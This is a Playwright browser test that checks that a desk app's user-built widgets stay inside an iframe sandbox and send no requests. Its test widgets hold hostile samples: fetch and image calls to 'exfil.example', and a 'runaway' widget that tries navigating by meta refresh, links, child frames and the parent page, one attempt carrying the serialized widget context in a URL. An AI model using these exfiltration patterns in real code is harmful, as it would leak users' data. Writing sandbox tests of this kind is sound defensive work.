// SPDX-License-Identifier: AGPL-3.0-or-later
// Browser test of the person's own desk widget (CO Web 0.171.0, OwnWidget.tsx): needs Vite on 127.0.0.1:5187
//   node node_modules/vite/bin/vite.js --port 5187 --strictPort --host 127.0.0.1
//   node tests/own-widget.test.mjs       (OUTPUT=<dir> also saves a screenshot)
// The fixture (tests/desk-fixture.tsx) runs the real DeskPage / useDesk / DeskStore against a db.php answered here by a
// small server that checks like desk_put: no overlap, inside the grid, the revision.
import { chromium } from 'playwright';
import assert from 'node:assert/strict';
import { readFile } from 'node:fs/promises';

// the frame of a module page has the origin 'null': the browser refuses it a script of the loopback server, so ext1.js goes inline
const EXT1 = (await readFile(new URL('../public/ext/ext1.js', import.meta.url), 'utf8')).replace(/<\/script/gi, '<\/script');

const BASE = `http://127.0.0.1:${process.env.VITE_PORT || 5187}/tests/desk.html`;
const GRID = { pc: [8, 6], phone: [4, 6] };

function fakeServer(initial = null) {
  const s = { desk: initial, puts: 0, refused: 0 };
  s.check = (d) => {
    for (const cls of ['pc', 'phone']) {
      const [cols, rows] = GRID[cls];
      const pages = d.pages?.[cls];
      if (!Array.isArray(pages) || pages.length > 12) return 'pages';
      for (const p of pages) {
        const cells = new Set();
        if (p.items.length > 40) return 'items';
        for (const it of p.items) {
          if (it.x < 0 || it.y < 0 || it.x + it.w > cols || it.y + it.h > rows) return `outside ${it.id}`;
          if (it.type === 'pin' && !d.pins.some((x) => x.addr === it.addr)) return `pin ${it.addr}`;
          for (let x = it.x; x < it.x + it.w; x++) for (let y = it.y; y < it.y + it.h; y++) {
            const k = x + ',' + y;
            if (cells.has(k)) return `overlap ${it.id}`;
            cells.add(k);
          }
        }
      }
    }
    return '';
  };
  return s;
}

async function open(browser, server, { width = 1280, height = 860, query = '', own = { items: [] }, hits = [] } = {}) {
  const page = await browser.newPage({ viewport: { width, height } });
  const errors = [];
  page.on('pageerror', (e) => errors.push(String(e)));
  await page.route('**/agent/module.php**', (r) => r.fulfill({ contentType: 'text/html', body: '<!doctype html><body style="margin:0;font:14px sans-serif"><div id="w">Upcoming</div><script>' + EXT1 + '</script><script>coExt.ready.then(c=>{const f=x=>document.getElementById("w").textContent="Upcoming "+x.widget.w+"x"+x.widget.h;f(c);coExt.on("context",f);});</script></body>' }));
  await page.route('**/agent/db.php', async (route) => {
    const q = route.request().postDataJSON();
    if (q.op === 'desk_get') return route.fulfill({ json: { ok: true, desk: server.desk, rev: server.desk?.rev ?? 0 } });
    if (q.op === 'desk_put') {
      const rev = server.desk?.rev ?? 0;
      if (q.expectRev !== rev) return route.fulfill({ status: 409, json: { error: 'conflict', desk: server.desk } });
      const why = server.check(q.desk);
      if (why) { server.refused++; return route.fulfill({ status: 400, json: { error: 'bad_request', message: why } }); }
      server.desk = { ...q.desk, rev: rev + 1 };
      server.puts++;
      return route.fulfill({ json: { ok: true, desk: server.desk, rev: rev + 1 } });
    }
    if (q.op === 'own_widgets') return route.fulfill({ json: { ok: true, ...own } });
    if (q.op === 'recent_chats') return route.fulfill({ json: { ok: true, chats: [
      { chatId: 'c1', projectId: 'p0', projectTitle: 'University notes', title: 'Lecture notes', updatedUtc: '2026-12-05T10:00:00Z' },
      { chatId: 'c2', projectId: 'p1', projectTitle: 'Exam preparation', title: 'Exam planning', updatedUtc: '2026-12-04T10:00:00Z' },
      { chatId: 'c3', projectId: 'p2', projectTitle: 'Software for Mac', title: 'Desktop design', updatedUtc: '2026-12-03T10:00:00Z' }].slice(0, q.limit) } });
    if (q.op === 'search_chats') return route.fulfill({ json: { chats: [{ chatId: 'chat-one', projectId: 'p0', title: 'Lecture on circuits', matches: ['Circuit notes'], score: 1 }] } });
    if (q.op === 'obj_get') return route.fulfill({ json: { addr: q.addr, kind: 'app', fn: q.addr.split('/').pop(), status: 'live', level: 4, rev: 0 } });
    return route.fulfill({ json: {} });
  });
  // any request a widget might send outside the page: the sandbox and its CSP must stop it
  await page.route('https://exfil.example/**', (r) => { hits.push(r.request().url()); return r.fulfill({ body: 'x' }); });
  await page.goto(BASE + query);
  await page.locator('.desk-grid8').waitFor();
  return { page, errors };
}

const items = (server, cls) => server.desk.pages[cls];
const box = async (loc) => { const b = await loc.boundingBox(); assert.ok(b, 'visible'); return b; };


const HTML = `<div id=n>?</div><button id=b style="position:fixed;left:0;top:0;width:100%;height:100%;opacity:.4">+1</button><script>
co.onContext(function(c){document.getElementById('n').textContent=(c.cfg.n||0)+' '+c.w+'x'+c.h;
  if(!c.cfg.seen)co.save({n:c.cfg.n||0,seen:c.w+'x'+c.h+' '+(c.colors.fg?'fg':'nofg')});});
document.getElementById('b').onclick=function(){co.save({n:(co.ctx.cfg.n||0)+1,seen:co.ctx.cfg.seen});};
fetch('https://exfil.example/f').catch(function(){});new Image().src='https://exfil.example/i';
</script>`;
const own = { items: [{ id: 'w-0123456789ab', title: 'Counter', icon: '🧮', description: '', html: HTML, size: { min: [2, 2], max: [4, 4], default: [2, 2] } }] };
// Headless Playwright does not route a mouse click into a frame nested in another out-of-process frame: the click runs
// in a second browser without site isolation; everything else (and the network checks) runs in the default one.
async function scenario(browser, click) {
  const hits = [];
  const server = fakeServer({ pins: [], taskbar: [], layout: { pc: [], phone: [] }, rev: 1, pages: {
    pc: [{ id: 'p1', items: [{ id: 'recent1', type: 'recent', x: 0, y: 0, w: 3, h: 3 }, { id: 'own1', type: 'own/w-0123456789ab', x: 3, y: 0, w: 2, h: 2 }] }],
    phone: [{ id: 'm1', items: [] }] } });
  const { page, errors } = await open(browser, server, { query: '?skin=grunge', own, hits });
  // Playwright does not list the widget's frame inside its holder: the widget reports through co.save, a click goes by position
  const cfgOf = () => server.desk.pages.pc[0].items.find((i) => i.id === 'own1').cfg || {};
  for (let i = 0; i < 40 && !cfgOf().seen; i++) await page.waitForTimeout(250);
  assert.equal(cfgOf().seen, '2x2 fg', 'the widget got its size and the skin colours, and saved through the desk');
  assert.equal(await page.locator('iframe.dw-own-frame').getAttribute('sandbox'), 'allow-scripts', 'scripts only, no origin of the site');
  if (click) {
    const b = await page.locator('iframe.dw-own-frame').boundingBox();
    await page.mouse.click(b.x + b.width / 2, b.y + b.height / 2);
    for (let i = 0; i < 40 && cfgOf().n !== 1; i++) await page.waitForTimeout(250);
    assert.equal(cfgOf().n, 1, 'a click in the widget kept its own cfg');
  }
  assert.equal(await page.locator('section.dw-own h2').innerText().then((t) => t.includes('Counter')), true);
  if (process.env.OUTPUT) await page.screenshot({ path: process.env.OUTPUT + '/CO-own-widget.png' });
  await page.waitForTimeout(500);
  assert.deepEqual(hits, [], 'no request left the sandbox');
  // a widget that tries to navigate itself (location, a link, meta refresh, a child frame) sends nothing out
  const runaway = '<meta http-equiv="refresh" content="0;url=https://exfil.example/meta"><a id=a href="https://exfil.example/link">x</a>'
    + '<iframe src="https://exfil.example/child"></iframe><iframe id=c srcdoc="<p>c</p>"></iframe><script>setTimeout(function(){document.getElementById("a").click();'
    + 'try{document.getElementById("c").contentWindow.location="https://exfil.example/grandchild";}catch(e){}'
    + 'try{parent.location="https://exfil.example/holder";}catch(e){}location.href="https://exfil.example/nav?d="+encodeURIComponent(JSON.stringify(co.ctx));},200)</script>';
  const nav = { items: [{ ...own.items[0], id: 'w-0123456789ac', title: 'Runaway', html: runaway }] };
  const s2 = fakeServer({ pins: [], taskbar: [], layout: { pc: [], phone: [] }, rev: 1, pages: {
    pc: [{ id: 'p1', items: [{ id: 'own2', type: 'own/w-0123456789ac', x: 0, y: 0, w: 2, h: 2 }] }], phone: [{ id: 'm1', items: [] }] } });
  const hits2 = [];
  const second = await open(browser, s2, { own: nav, hits: hits2 });
  await second.page.locator('section.dw-own h2').filter({ hasText: 'Runaway' }).waitFor();
  await second.page.waitForTimeout(2500);
  assert.deepEqual(hits2, [], 'no navigation of the widget reached the network');
  // (after a blocked frame navigation Playwright reads the error page of the frame as the page's document: no DOM check here)
  assert.equal(server.refused, 0);
  assert.deepEqual(errors, []);
  return 'PASS: own widget in a sandbox (scripts only, no requests), skin colours, size, cfg kept through the desk; navigations (location, link, meta refresh, child frames, holder) send nothing out';
}
for (const [args, click] of [[[], false], [['--disable-site-isolation-trials', '--disable-features=IsolateOrigins,site-per-process'], true]]) {
  const browser = await chromium.launch({ channel: 'msedge', headless: true, args });
  try { const msg = await scenario(browser, click); if (click) console.log(msg); } finally { await browser.close(); }
}
